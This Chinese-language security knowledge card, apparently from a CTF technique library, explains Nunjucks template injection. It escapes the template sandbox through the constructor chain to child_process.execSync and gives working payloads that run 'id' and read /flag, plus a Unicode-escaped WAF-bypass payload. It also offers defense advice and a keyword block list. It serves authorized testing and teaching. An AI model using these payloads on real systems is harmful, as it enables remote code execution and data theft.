---
id: web-nodejs-ssti-nunjucks-sandbox-escape-constructor-childprocess
title: Nunjucks SSTI 沙箱逃逸：range/'string'.constructor 取 Function → global.process.mainModule.require('child_process')，字符串拼接+方括号+Unicode 绕 WAF
type: scenario
domain: web
path: web/nodejs/ssti
technique: nunjucks-ssti-sandbox-escape-constructor-childprocess
aliases:
- Nunjucks SSTI
- range.constructor
- string.constructor.constructor
- Nunjucks 沙箱逃逸
- Node.js 模板注入
- global.process.mainModule
- child_process execSync
- mainModule require
tags:
- web
- nodejs
- ssti
- nunjucks
- sandbox-escape
- rce
- waf-bypass
- constructor
- child-process
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V753
  verified_at: '2026-11-14T12:40:17+08:00'
  notes: 已对照原文与5张图逐图核对：图01/02 任意账号登录后用户名回显；图03 提交 {{}} 的 Nunjucks 报错栈（_prettifyError→Template.render→Environment.renderString→index.js Object.<anonymous>→routes/users.js getHTML）确认 renderString 模板注入；图04 绕 WAF payload 执行 id 回显 uid=999(cfter)；图05 cat /flag 回显 flag{b7f411e2-...}。WAF 关键字表与字符串拼接（"toSt"+"ring"）、方括号取属性、\uXXXX+URL 编码三类绕过均与原文一致；range/cycler/joiner 全局函数与 range.constructor/string.constructor.constructor 到 Function 的原理链正确。dedup：与 Node vm/vm2/n8n 等沙箱逃逸卡入口与 payload 形态不同，非同一链；库内无其他 Nunjucks 卡。原文未标注组件受影响版本（CTF 环境），未设 affected_versions。未验证点：未在本机复现、未访问文中目标。
---

## 一句话结论

当 Node.js 应用把用户输入当作 Nunjucks 模板执行（如登录用户名在 `/users/home` 被 `renderString` 渲染）时，虽然 Nunjucks 把 `global`/`root` 等全局对象从模板环境剥离，但 `range`/`cycler`/`joiner` 三个可调用函数仍是 JS 对象，`range.constructor(...)` 即可拿到 `Function` 构造函数并执行任意 JS；用 `global.process.mainModule.require('child_process').execSync(...)` 命令执行，配合字符串拼接拆分关键字、方括号代替点号、`\uXXXX` 转义与 URL 编码可绕过关键字 WAF。

## 原理

- **注入点**：题目登录任意账号后，服务端把用户名交给 `nunjucks.renderString()` 渲染（报错栈可见 `Environment.renderString` → `routes/users.js getHTML`）。`{{7*7}}` 返回 49、提交 `{{}}` 报 `unexpected token: }}`（nunjucks `_prettifyError`），据此确认是 Nunjucks 且输入作为模板代码求值，而不是普通变量插值。
- **Nunjucks 的“沙箱”**：Nunjucks 模板在隔离环境中执行，全局对象被移除，`{{root}}`、`{{global}}` 无回显，无法直接访问 Node 全局。但它保留了三个可调用的全局函数 `range`、`cycler`、`joiner`。
- **原型链是逃逸口**：任何 JS 函数都是对象，其 `constructor` 属性指向 `Function` 构造函数；`range.constructor("...")` 等价于 `new Function("...")`，把字符串编译成可执行函数，再跟一个 `()` 立即调用。字符串同理：`'string'.constructor` 是 `String`，`String.constructor` 是 `Function`，所以 `'string'.constructor.constructor(...)` 或 `'string'.toString.constructor(...)` 均可到达 `Function`。
- **执行命令**：在生成的函数体内使用 Node 全局对象 `global.process.mainModule.require('child_process')` 加载子进程模块，再 `execSync('id').toString()` 取回显。`mainModule` 指向应用入口模块，其 `require` 就是 Node 的模块加载器；`child_process.execSync` 直接执行系统命令并返回 Buffer，转字符串即可把结果渲染到页面。
- **为什么沙箱必然失效**：沙箱目标是“模板里拿不到全局对象”，但 JS 的语言机制允许从任意函数/对象顺着 `constructor` 原型链取到 `Function`；`Function` 构造出的代码运行在 Node 主上下文，全局对象随之恢复。除非把 `Function`/`constructor` 从原型链上移除（会破坏引擎自身），否则无法阻断。
- **WAF 绕过的三类手法**（题目 WAF 过滤了 `joiner|'|range|root|cycler|constructor|toString|mainModule|main|require|.|process|exec|object|file|spawn|eval|concat|base|buffer|from|空格`）：
  1. **字符串拼接**：把被过滤的属性名拆成两段字符串再相加——`"toSt"+"ring"`、`"const"+"ructor"`，模板求值后拼回完整属性名；
  2. **方括号取属性**：`obj["toString"]` 代替 `obj.toString`，绕过对 `.` 的过滤；
  3. **Unicode 转义**：在传给 `Function` 的字符串里把 `process`、`mainModule`、`require`、`child_process`、`execSync` 等写成 `pr...`，Nunjucks 解析字符串后生成含转义的 JS 源码，`Function` 求值时还原成关键字，WAF 只看到十六进制转义；最后把整个 payload URL 编码通过请求参数提交。

## 触发条件

- Node.js + Nunjucks，且用户可控内容被作为**模板源码**渲染（`nunjucks.renderString(userInput)`、`res.render(userInput, ...)` 等），而不是仅作为上下文变量传入普通模板。
- 模板表达式被求值（`{{ }}` 可用）；应用能加载 `child_process`（Node 默认内置）。
- 目标 Node 版本的 `global.process.mainModule` 可用（传统 CommonJS 入口下可用；新版 Node/ESM 入口可能为 undefined，需换其他全局链）。
- 授权测试/CTF 环境。

## 利用步骤

1. 找到回显位置（本例 `/users/home` 用户名），提交 `{{7*7}}` 确认模板求值，结果为 49。
2. 提交畸形表达式（如 `{{}}`）触发 Nunjucks 报错，根据 `nunjucks/src/lib.js`、`Environment.renderString` 栈信息确认引擎。
3. 验证构造函数链：`{{range.constructor("return 1+1")()}}` 应返回 2；也可用 `{{'string'.constructor.constructor("return 1+1")()}}`。
4. 执行命令：`{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}`。
5. 若被 WAF 拦截，按上面三类手法改写：拆分属性名、全部用方括号访问、对敏感词做 `\uXXXX` 转义，并对整段 payload URL 编码。
6. 读取目标文件：把 `id` 换成 `cat /flag`（或业务相关命令），输出直接渲染在页面中。

## PoC

```text
# 1) 引擎确认
{{7*7}}            -> 49
{{}}               -> Template render error: unexpected token: }}

# 2) 构造函数链
{{range.constructor("return 1+1")()}}
{{'string'.constructor.constructor("return 1+1")()}}

# 3) 命令执行
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

```text
# 4) 绕 WAF：字符串拼接 + 方括号 + \uXXXX（模板中写成 \\uXXXX，Function 求值时还原）
{{"string"["toSt"+"ring"]["const"+"ructor"]("return(global[\"\\u0070\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073\"][\"\\u006d\\u0061\\u0069\\u006e\\u004d\\u006f\\u0064\\u0075\\u006c\\u0065\"][\"\\u0072\\u0065\\u0071\\u0075\\u0069\\u0072\\u0065\"](\"\\u0063\\u0068\\u0069\\u006c\\u0064\\u005f\\u0070\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073\")[\"\\u0065\\u0078\\u0065\\u0063\\u0053\\u0079\\u006e\\u0063\"](\"\\u0063\\u0061\\u0074\\u0020\\u002f\\u0066\\u006c\\u0061\\u0067\")[\"\\u0074\\u006f\\u0053\\u0074\\u0072\\u0069\\u006e\\u0067\"]())")()}}
```

说明：最后一行为 `{{'string'.constructor.constructor("return global.process.mainModule.require('child_process').execSync('cat /flag').toString()")()}}` 的 WAF 绕过等价形式；实际提交时对整段再做 URL 编码。

## 变体与关联

- **可达构造函数的对象**：`range`、`cycler`、`joiner` 任一可调用全局函数；任意字符串的 `.constructor.constructor`；`toString`/`valueOf` 等原型方法同样能回到 `Function`。
- **Node 版本差异**：`process.mainModule` 在新版 Node/ESM 入口下可能为 undefined；可改用 `global.process.constructor.constructor('return process')()` 取回 process，或通过其他可触达的模块加载链（如 `module.constructor._load`、`process.binding`）加载 `child_process`。
- **同族 Node 模板注入**：EJS 的 `<%= %>` 注入与 `settings[view options][outputFunctionName]` 链见 [[web-nodejs-ssti-ejs-announcement-content-rce]]、[[web-nodejs-ssti-ejs-cve-2022-29078-settings-view-options-rce]]；Handlebars AST 注入见 [[web-nodejs-ssti-handlebars-ast-injection]]。
- **引擎识别**：`{{7*7}}`/报错栈的多引擎对照见 [[web-generic-ssti-engine-identification-decision-tree-errors]]。
- **WAF 绕过通用思路**：字符串拼接/等价语法拆分关键字见 [[web-generic-ssti-waf-string-concat-eq-globals-bypass]]。

## 检测与防御

- **代码层**：禁止把用户输入作为模板源码（`renderString(userInput)`、`res.render(userInput)`）；模板必须预编译或固定，用户数据只通过上下文变量传入并做类型/白名单校验；不要依赖 Nunjucks 的“沙箱”作为安全边界。
- **WAF/检测**：拦截或告警 `constructor`、`__proto__`、`prototype`、`child_process`、`mainModule`、`process`、`require`、`Function` 等关键字及其拼接/转义变体；关注 `{{`/`{%` 出现在用户数据中的请求；对同一用户短时间内大量模板语法探测做风控。
- **运行时**：应用以最小权限运行，禁用不必要的 Node 内置模块（策略/沙箱化运行），容器隔离并限制命令执行与文件读取；开启进程级审计与异常模板渲染告警。
- **测试侧提醒**：本卡为授权环境/CTF 的模板注入方法，payload 中的路径与命令需按目标调整。
